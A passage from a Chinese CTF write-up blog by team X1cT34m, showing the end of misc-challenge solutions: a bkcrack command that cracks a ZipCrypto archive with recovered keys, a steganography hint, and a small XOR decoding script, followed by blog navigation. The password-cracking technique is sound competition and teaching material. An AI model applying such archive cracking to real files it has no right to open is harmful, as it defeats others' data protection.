You may resume the attack with the option: --continue-attack 339160
[16:26:00] Keys
33b19021 93c4a78d 9ceed931

bkcrack -C flag.zip -c flag.txt -k 33b19021 93c4a78d 9ceed931 -d flag
```

### pcb5-Hidden | solved

Lsb Steghide

### pcb5-whiteout | solved

blobs/d53154d4f2499c5c31fdd61d359d2a9a0b9076ac639b102bb913c752f5769cfb： 用容器里的decode.py解出原内容： decode.py

```
KEY = 0x37

def decode(path):
 with open(path, "rb") as f:
 data = f.read()
 return bytes(b ^ KEY for b in data)

if __name__ == "__main__":
 print(decode("syslog.bin"))
```

#### 2025“羊城杯”网络安全大赛 初赛 Writeup by X1cT34m

#### 第十九届全国大学生信息安全竞赛 初赛 Writeup by X1cT34m

### 猜你喜欢

第十九届全国大学生信息安全竞赛 初赛 Writeup by X1cT34m

#### 第十九届全国大学生信息安全竞赛 初赛 Writeup by X1cT34m

2025“羊城杯”网络安全大赛 初赛 Writeup by X1cT34m

#### 2025“羊城杯”网络安全大赛 初赛 Writeup by X1cT34m

2025“湾区杯”网络安全大赛 初赛 Writeup by X1cT34m

#### 2025“湾区杯”网络安全大赛 初赛 Writeup by X1cT34m

“磐石行动”2025第三届全国高校网络安全攻防活动 复赛 Writeup by X1cT34m

#### “磐石行动”2025第三届全国高校网络安全攻防活动 复赛 Writeup by X1cT34m

“磐石行动”2025第三届全国高校网络安全攻防活动 初赛 Writeup by X1cT34m

#### “磐石行动”2025第三届全国高校网络安全攻防活动 初赛 Writeup by X1cT34m

ACTF 2025 Writeup by X1cT34m

#### ACTF 2025 Writeup by X1cT34m

### 发表评论 点击这里取消回复。

我真的不是自黑!

### 文章目录

1. Web 1.1. pcb5-ez_php | solved 1.2. pcb5-Uplssse | solved 1.3. pcb5-ezDjango | solved

1.1. pcb5-ez_php | solved

1.2. pcb5-Uplssse | solved

1.3. pcb5-ezDjango | solved

2. Pwn 2.1. pcb5-myZoo | solved 2.2. pcb5-Pivoting | solved

2.1. pcb5-myZoo | solved

2.2. pcb5-Pivoting | solved

3. Reverse 3.1. pcb5-LinuxChal | Solved 3.2. pcb5-Get_My_Emoji | Solved

3.1. pcb5-LinuxChal | Solved

3.2. pcb5-Get_My_Emoji | Solved

4. Crypto 4.1. pcb5-true_or_false | solved 4.2. pcb5-babyRSA | solved 4.3. pcb5-PECO | solved 4.4. pcb5-weak_leak | solved 4.5. pcb5-budo的pem | solved

4.1. pcb5-true_or_false | solved

4.2. pcb5-babyRSA | solved

4.3. pcb5-PECO | solved

4.4. pcb5-weak_leak | solved

4.5. pcb5-budo的pem | solved

5. Misc 5.1. pcb5-ZipCracker | solved 5.2. pcb5-Hidden | solved 5.3. pcb5-whiteout | solved

5.1. pcb5-ZipCracker | solved

5.2. pcb5-Hidden | solved

5.3. pcb5-whiteout | solved

### 热门文章

暂无文章

### 最新评论

### 标签云

Copyright © 2026 小绿草信息安全实验室 · Powered By WordPress · X1cT34m Theme

### 关注我们的公众号
